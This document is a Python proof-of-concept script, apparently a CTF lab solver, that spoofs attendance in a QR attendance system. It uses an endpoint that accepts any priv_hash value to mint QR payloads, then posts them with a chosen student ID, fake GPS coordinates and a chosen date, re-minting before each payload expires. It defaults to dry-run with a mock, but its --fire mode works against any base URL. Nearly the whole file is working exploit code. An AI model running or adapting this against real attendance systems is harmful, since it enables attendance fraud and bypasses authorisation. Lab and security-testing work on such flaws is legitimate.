#!/usr/bin/env python3
"""
CTF Lab Solver — QR Attendance Spoofing PoC

Demonstrates the bug pattern where:
  - Endpoint 1 (generateQRdata) mints QR payloads with weak auth on priv_hash
  - Endpoint 2 (qrAttendance) echoes/registers the payload without validation

Default mode is DRY-RUN (no POST). Use --fire to actually send.
Self-test mode runs against an in-memory mock of endpoint 1.
"""

import argparse
import base64
import binascii
import json
import sys
import time
import hmac
import hashlib
import random
from dataclasses import dataclass, field
from typing import Optional, Dict, Any, Tuple
from urllib.parse import urlencode

import urllib.request
import urllib.error


# ---------------------------------------------------------------------------
# Data structures
# ---------------------------------------------------------------------------

@dataclass
class QRPayload:
    """Parsed QR payload with metadata."""
    raw: str
    parsed: Dict[str, Any]
    format: str  # "jwt" | "base64json" | "hex" | "kv" | "raw"
    ttl: int
    minted_at: float = field(default_factory=time.time)

    @property
    def expires_at(self) -> float:
        return self.minted_at + self.ttl

    @property
    def seconds_remaining(self) -> float:
        return max(0.0, self.expires_at - time.time())

    @property
    def is_expired(self) -> bool:
        return time.time() >= self.expires_at


@dataclass
class LabConfig:
    """Connection configuration for the lab service."""
    base_url: str = "http://127.0.0.1:8080"
    session_token: str = ""
    priv_hash: str = "anything"  # bug: any value accepted
    timeout: int = 10


# ---------------------------------------------------------------------------
# Flexible QR payload parser
# ---------------------------------------------------------------------------

class QRParser:
    """
    Attempts to parse QR payload data in multiple formats:
      1. JWT (header.payload.signature)
      2. Base64-encoded JSON
      3. Hex-encoded string
      4. Key=value pairs (pipe, semicolon, or ampersand separated)
      5. Raw JSON
    """

    @staticmethod
    def parse(data: str, ttl: int) -> QRPayload:
        """Try all parsers in order, return first success."""
        parsers = [
            QRParser._try_jwt,
            QRParser._try_base64_json,
            QRParser._try_hex,
            QRParser._try_kv,
            QRParser._try_raw_json,
        ]
        for parser in parsers:
            result = parser(data)
            if result is not None:
                fmt, parsed = result
                return QRPayload(raw=data, parsed=parsed, format=fmt, ttl=ttl)

        # Fallback: treat as opaque
        return QRPayload(raw=data, parsed={"_raw": data}, format="raw", ttl=ttl)

    @staticmethod
    def _try_jwt(data: str) -> Optional[Tuple[str, Dict]]:
        """Parse JWT: header.payload.signature (base64url segments)."""
        parts = data.split(".")
        if len(parts) != 3:
            return None
        try:
            def b64url_decode(s: str) -> bytes:
                # Pad to multiple of 4
                pad = 4 - len(s) % 4
                if pad != 4:
                    s += "=" * pad
                return base64.urlsafe_b64decode(s)

            header = json.loads(b64url_decode(parts[0]))
            payload = json.loads(b64url_decode(parts[1]))
            # Signature is opaque bytes; include as hex for reference
            sig_bytes = b64url_decode(parts[2])
            parsed = {
                "_jwt_header": header,
                "_jwt_signature_hex": sig_bytes.hex(),
                **payload,
            }
            return ("jwt", parsed)
        except (ValueError, json.JSONDecodeError, binascii.Error):
            return None

    @staticmethod
    def _try_base64_json(data: str) -> Optional[Tuple[str, Dict]]:
        """Parse base64-encoded JSON (with or without padding)."""
        try:
            # Try standard base64
            padded = data + "=" * (4 - len(data) % 4) if len(data) % 4 else data
            decoded = base64.b64decode(padded)
            obj = json.loads(decoded)
            if isinstance(obj, dict):
                return ("base64json", obj)
        except (ValueError, json.JSONDecodeError, binascii.Error):
            pass
        try:
            # Try URL-safe base64
            padded = data + "=" * (4 - len(data) % 4) if len(data) % 4 else data
            decoded = base64.urlsafe_b64decode(padded)
            obj = json.loads(decoded)
            if isinstance(obj, dict):
                return ("base64json", obj)
        except (ValueError, json.JSONDecodeError, binascii.Error):
            pass
        return None

    @staticmethod
    def _try_hex(data: str) -> Optional[Tuple[str, Dict]]:
        """Parse hex-encoded data (try to decode as UTF-8 JSON or kv)."""
        try:
            decoded = bytes.fromhex(data).decode("utf-8")
            # Try JSON first
            try:
                obj = json.loads(decoded)
                if isinstance(obj, dict):
                    return ("hex", obj)
            except json.JSONDecodeError:
                pass
            # Try kv
            kv = QRParser._parse_kv_string(decoded)
            if kv:
                return ("hex", kv)
            # Just return decoded string
            return ("hex", {"_decoded": decoded})
        except (ValueError, UnicodeDecodeError):
            return None

    @staticmethod
    def _try_kv(data: str) -> Optional[Tuple[str, Dict]]:
        """Parse key=value pairs separated by |, ;, or &."""
        kv = QRParser._parse_kv_string(data)
        if kv and len(kv) > 1:
            return ("kv", kv)
        return None

    @staticmethod
    def _try_raw_json(data: str) -> Optional[Tuple[str, Dict]]:
        """Parse raw JSON."""
        try:
            obj = json.loads(data)
            if isinstance(obj, dict):
                return ("raw", obj)
        except json.JSONDecodeError:
            pass
        return None

    @staticmethod
    def _parse_kv_string(s: str) -> Optional[Dict[str, str]]:
        """Parse pipe/semicolon/ampersand-separated key=value pairs."""
        for sep in ["|", ";", "&"]:
            if sep in s and "=" in s:
                pairs = s.split(sep)
                kv = {}
                for pair in pairs:
                    if "=" in pair:
                        k, _, v = pair.partition("=")
                        k, v = k.strip(), v.strip()
                        if k:
                            kv[k] = v
                if kv:
                    return kv
        return None


# ---------------------------------------------------------------------------
# HTTP client for lab endpoints
# ---------------------------------------------------------------------------

class LabClient:
    """HTTP client for the lab QR attendance service."""

    def __init__(self, config: LabConfig):
        self.config = config
        self.parser = QRParser()

    def _headers(self) -> Dict[str, str]:
        return {
            "Content-Type": "application/json",
            "Accept": "application/json",
            "Cookie": f"session={self.config.session_token}",
            "User-Agent": "ctf-lab-solver/1.0",
        }

    def _request(self, method: str, url: str, body: Optional[bytes] = None) -> Tuple[int, Dict]:
        """Make HTTP request, return (status_code, response_json_or_text)."""
        req = urllib.request.Request(url, data=body, method=method)
        for k, v in self._headers().items():
            req.add_header(k, v)
        try:
            with urllib.request.urlopen(req, timeout=self.config.timeout) as resp:
                status = resp.status
                data = resp.read().decode("utf-8")
        except urllib.error.HTTPError as e:
            status = e.code
            data = e.read().decode("utf-8", errors="replace")
        except urllib.error.URLError as e:
            raise ConnectionError(f"Cannot reach {url}: {e.reason}")

        try:
            return status, json.loads(data)
        except json.JSONDecodeError:
            return status, {"_raw": data}

    # -- Endpoint 1: generateQRdata -----------------------------------------

    def mint_qr(self, acid: str, groupid: str, oid: str,
                priv_hash: Optional[str] = None) -> QRPayload:
        """
        Call GET generateQRdata to mint a QR payload.
        Bug: priv_hash is not validated — any value works.
        """
        ph = priv_hash or self.config.priv_hash
        params = urlencode({
            "priv_hash": ph,
            "acid": acid,
            "groupid": groupid,
            "oid": oid,
        })
        url = f"{self.config.base_url}/generateQRdata?{params}"
        status, resp = self._request("GET", url)

        if status != 200:
            raise RuntimeError(f"generateQRdata returned HTTP {status}: {resp}")

        ttl = resp.get("ttl", 60)
        data = resp.get("data", "")
        if not data:
            raise RuntimeError(f"generateQRdata returned empty data: {resp}")

        payload = self.parser.parse(data, ttl)
        return payload

    # -- Endpoint 2: qrAttendance -------------------------------------------

    def post_attendance(self, student_id: str, payload: QRPayload,
                        attendance_date: str, lat: float, lng: float) -> Tuple[int, Dict]:
        """
        POST to qrAttendance endpoint.
        NOTE: This endpoint is not deployed yet in the lab.
        """
        body = json.dumps({
            "qrText": payload.raw,
            "attendanceDate": attendance_date,
            "lat": lat,
            "lng": lng,
        }).encode("utf-8")
        url = f"{self.config.base_url}/qrAttendance?sih={student_id}"
        return self._request("POST", url, body)


# ---------------------------------------------------------------------------
# Mock server (for self-test mode)
# ---------------------------------------------------------------------------

class MockLabService:
    """
    In-memory mock of endpoint 1 (generateQRdata).
    Simulates the vulnerable behavior: accepts any priv_hash.
    """

    def __init__(self, secret: str = "mock-secret"):
        self.secret = secret
        self.mint_count = 0

    def generate_qr(self, acid: str, groupid: str, oid: str,
                    priv_hash: str) -> Dict[str, Any]:
        """Simulate the vulnerable QR generation."""
        self.mint_count += 1
        timestamp = int(time.time())
        ttl = 30  # 30 second TTL for testing

        # Simulate a JWT-like payload (the "real" service might do this)
        header = {"alg": "HS256", "typ": "JWT"}
        payload_data = {
            "acid": acid,
            "groupid": groupid,
            "oid": oid,
            "iat": timestamp,
            "exp": timestamp + ttl,
            "nonce": random.randint(100000, 999999),
        }

        def b64url(data: bytes) -> str:
            return base64.urlsafe_b64encode(data).decode().rstrip("=")

        h = b64url(json.dumps(header).encode())
        p = b64url(json.dumps(payload_data).encode())
        # Fake signature (the bug: it's not actually verified on mint)
        sig_input = f"{h}.{p}".encode()
        sig = hmac.new(self.secret.encode(), sig_input, hashlib.sha256).digest()
        s = b64url(sig)

        return {"ttl": ttl, "data": f"{h}.{p}.{s}"}


# ---------------------------------------------------------------------------
# TTL-aware re-mint loop
# ---------------------------------------------------------------------------

def run_ttl_loop(client: LabClient, mock: Optional[MockLabService],
                 acid: str, groupid: str, oid: str,
                 student_id: str, lat: float, lng: float,
                 attendance_date: str, dry_run: bool,
                 max_iterations: int = 5,
                 re_mint_margin: float = 2.0) -> None:
    """
    Main loop: mint QR → (optionally) POST → wait → re-mint before expiry.

    Args:
        re_mint_margin: seconds before expiry to trigger re-mint
        max_iterations: safety limit on loop count
    """
    print(f"[*] TTL loop starting (dry_run={dry_run}, max_iter={max_iterations})")
    print(f"[*] Target: acid={acid}, groupid={groupid}, oid={oid}")
    print(f"[*] Student: {student_id}, GPS: ({lat}, {lng}), Date: {attendance_date}")
    print()

    for i in range(max_iterations):
        print(f"--- Iteration {i+1}/{max_iterations} ---")

        # Step 1: Mint QR payload
        if mock:
            resp = mock.generate_qr(acid, groupid, oid, client.config.priv_hash)
            payload = QRParser.parse(resp["data"], resp["ttl"])
        else:
            payload = client.mint_qr(acid, groupid, oid)

        print(f"[+] Minted QR (format={payload.format}, ttl={payload.ttl}s)")
        print(f"    Parsed fields: {json.dumps(payload.parsed, indent=2, default=str)[:500]}")
        print(f"    Expires in {payload.seconds_remaining:.1f}s")

        # Step 2: POST attendance (or simulate in dry-run)
        if dry_run:
            print(f"[DRY-RUN] Would POST to qrAttendance?sih={student_id}")
            print(f"    Body: {{'qrText': '{payload.raw[:60]}...', "
                  f"'attendanceDate': '{attendance_date}', 'lat': {lat}, 'lng': {lng}}}")
        else:
            try:
                status, resp = client.post_attendance(
                    student_id, payload, attendance_date, lat, lng
                )
                print(f"[+] POST qrAttendance → HTTP {status}")
                print(f"    Response: {json.dumps(resp, indent=2)[:300]}")
            except ConnectionError as e:
                print(f"[!] POST failed (endpoint not deployed?): {e}")

        # Step 3: Wait until near expiry, then re-mint
        wait_time = payload.seconds_remaining - re_mint_margin
        if wait_time > 0 and i < max_iterations - 1:
            print(f"[*] Sleeping {wait_time:.1f}s before re-mint...")
            # For demo purposes, cap the sleep so the script finishes quickly
            actual_wait = min(wait_time, 2.0)
            time.sleep(actual_wait)
            if actual_wait < wait_time:
                print(f"    (Demo mode: shortened wait from {wait_time:.1f}s to {actual_wait}s)")
        else:
            print("[*] QR expired or last iteration, exiting loop.")
        print()

    print("[*] TTL loop complete.")


# ---------------------------------------------------------------------------
# Self-test mode
# ---------------------------------------------------------------------------

def self_test() -> bool:
    """Run self-test: mint+parse+echo against in-memory mock."""
    print("=" * 60)
    print("SELF-TEST: Mock endpoint 1 (generateQRdata)")
    print("=" * 60)

    mock = MockLabService(secret="test-secret")
    parser = QRParser()
    all_passed = True

    # Test 1: Mint and parse JWT format
    print("\n[Test 1] Mint + parse JWT payload")
    resp = mock.generate_qr("ACID001", "GRP01", "OID42", "bogus_hash")
    payload = parser.parse(resp["data"], resp["ttl"])
    assert payload.format == "jwt", f"Expected jwt, got {payload.format}"
    assert payload.parsed.get("acid") == "ACID001"
    assert payload.parsed.get("groupid") == "GRP01"
    assert payload.parsed.get("oid") == "OID42"
    assert payload.ttl == resp["ttl"]
    print(f"  ✓ Format: {payload.format}")
    print(f"  ✓ Fields: acid={payload.parsed['acid']}, groupid={payload.parsed['groupid']}")
    print(f"  ✓ TTL: {payload.ttl}s, expires in {payload.seconds_remaining:.1f}s")

    # Test 2: Parse base64-JSON format
    print("\n[Test 2] Parse base64-JSON payload")
    b64_data = base64.b64encode(json.dumps({"acid": "A1", "oid": "O1"}).encode()).decode()
    p2 = parser.parse(b64_data, 60)
    assert p2.format == "base64json", f"Expected base64json, got {p2.format}"
    assert p2.parsed.get("acid") == "A1"
    print(f"  ✓ Format: {p2.format}, acid={p2.parsed['acid']}")

    # Test 3: Parse hex format
    print("\n[Test 3] Parse hex-encoded payload")
    hex_data = json.dumps({"acid": "A2", "oid": "O2"}).encode().hex()
    p3 = parser.parse(hex_data, 60)
    assert p3.format == "hex", f"Expected hex, got {p3.format}"
    assert p3.parsed.get("acid") == "A2"
    print(f"  ✓ Format: {p3.format}, acid={p3.parsed['acid']}")

    # Test 4: Parse key-value format
    print("\n[Test 4] Parse kv-pairs payload")
    kv_data = "acid=A3|oid=O3|ts=1234567890"
    p4 = parser.parse(kv_data, 60)
    assert p4.format == "kv", f"Expected kv, got {p4.format}"
    assert p4.parsed.get("acid") == "A3"
    print(f"  ✓ Format: {p4.format}, acid={p4.parsed['acid']}")

    # Test 5: TTL expiry check
    print("\n[Test 5] TTL expiry logic")
    expired_payload = QRPayload(raw="x", parsed={}, format="raw", ttl=0)
    expired_payload.minted_at = time.time() - 10
    assert expired_payload.is_expired
    assert expired_payload.seconds_remaining == 0.0
    print(f"  ✓ Expired payload correctly detected")

    # Test 6: Echo simulation (dry-run POST body construction)
    print("\n[Test 6] POST body construction (echo)")
    test_payload = parser.parse(resp["data"], resp["ttl"])
    post_body = {
        "qrText": test_payload.raw,
        "attendanceDate": "2024-01-15",
        "lat": 40.7128,
        "lng": -74.0060,
    }
    body_json = json.dumps(post_body)
    assert "qrText" in body_json
    assert "attendanceDate" in body_json
    print(f"  ✓ POST body: {body_json[:100]}...")

    # Test 7: Mock accepts arbitrary priv_hash (the bug)
    print("\n[Test 7] Bug demonstration: arbitrary priv_hash accepted")
    for ph in ["", "garbage", "null", "0", "x" * 100]:
        r = mock.generate_qr("A", "G", "O", ph)
        assert "data" in r and "ttl" in r
    print(f"  ✓ Mock accepted {5} different priv_hash values without error")

    print("\n" + "=" * 60)
    print("ALL SELF-TESTS PASSED")
    print("=" * 60)
    return all_passed


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main():
    parser = argparse.ArgumentParser(
        description="CTF Lab Solver: QR Attendance Spoofing PoC",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Self-test (no network, uses mock):
  %(prog)s --self-test

  # Dry-run against lab (default, no POST):
  %(prog)s --base-url http://127.0.0.1:8080 --token abc123 \\
      --acid LESSON01 --group GRP-A --oid 42 --student STU001

  # Fire (actually POST to qrAttendance):
  %(prog)s --fire --base-url http://127.0.0.1:8080 --token abc123 \\
      --acid LESSON01 --group GRP-A --oid 42 --student STU001 \\
      --lat 40.7128 --lng -74.0060 --date 2024-01-15
        """,
    )

    # Mode flags
    parser.add_argument("--self-test", action="store_true",
                        help="Run self-test with in-memory mock (no network)")
    parser.add_argument("--fire", action="store_true", default=False,
                        help="Actually send POST to qrAttendance (default: dry-run)")

    # Connection
    parser.add_argument("--base-url", default="http://127.0.0.1:8080",
                        help="Base URL of lab service (default: http://127.0.0.1:8080)")
    parser.add_argument("--token", default="",
                        help="Session token for authentication")
    parser.add_argument("--timeout", type=int, default=10,
                        help="HTTP timeout in seconds (default: 10)")

    # QR generation parameters
    parser.add_argument("--acid", required=False, default="LESSON001",
                        help="Activity/class ID for QR generation")
    parser.add_argument("--group", dest="groupid", default="GRP-A",
                        help="Group ID for QR generation")
    parser.add_argument("--oid", default="42",
                        help="Organization/owner ID for QR generation")
    parser.add_argument("--priv-hash", default="anything",
                        help="priv_hash value (bug: any value accepted)")

    # Attendance POST parameters
    parser.add_argument("--student", default="STU001",
                        help="Student ID (sih parameter)")
    parser.add_argument("--lat", type=float, default=40.7128,
                        help="Latitude for GPS coordinates")
    parser.add_argument("--lng", type=float, default=-74.0060,
                        help="Longitude for GPS coordinates")
    parser.add_argument("--date", default="2024-01-15",
                        help="Attendance date (YYYY-MM-DD)")

    # Loop control
    parser.add_argument("--iterations", type=int, default=3,
                        help="Max TTL loop iterations (default: 3)")
    parser.add_argument("--margin", type=float, default=2.0,
                        help="Seconds before expiry to re-mint (default: 2.0)")

    args = parser.parse_args()

    # Self-test mode
    if args.self_test:
        success = self_test()
        sys.exit(0 if success else 1)

    # Normal mode
    config = LabConfig(
        base_url=args.base_url.rstrip("/"),
        session_token=args.token,
        priv_hash=args.priv_hash,
        timeout=args.timeout,
    )
    client = LabClient(config)

    print("=" * 60)
    print("CTF Lab Solver: QR Attendance Spoofing")
    print("=" * 60)
    print(f"  Mode: {'FIRE (will POST)' if args.fire else 'DRY-RUN (no POST)'}")
    print(f"  Target: {config.base_url}")
    print()

    if not args.fire:
        print("  ⚠  DRY-RUN MODE: No POST requests will be sent.")
        print("  ⚠  Use --fire to enable actual POST to qrAttendance.")
        print()

    # Run the TTL-aware loop
    # Note: In self-contained demo mode (no server), use mock
    use_mock = False
    try:
        # Quick connectivity check
        test_url = f"{config.base_url}/generateQRdata?priv_hash=test&acid=x&groupid=y&oid=z"
        client._request("GET", test_url)
    except (ConnectionError, Exception) as e:
        print(f"  [i] Lab service not reachable ({e}), using mock for demo.")
        use_mock = True

    mock = MockLabService() if use_mock else None

    run_ttl_loop(
        client=client,
        mock=mock,
        acid=args.acid,
        groupid=args.groupid,
        oid=args.oid,
        student_id=args.student,
        lat=args.lat,
        lng=args.lng,
        attendance_date=args.date,
        dry_run=not args.fire,
        max_iterations=args.iterations,
        re_mint_margin=args.margin,
    )

    print("\n[*] Done.")


if __name__ == "__main__":
    main()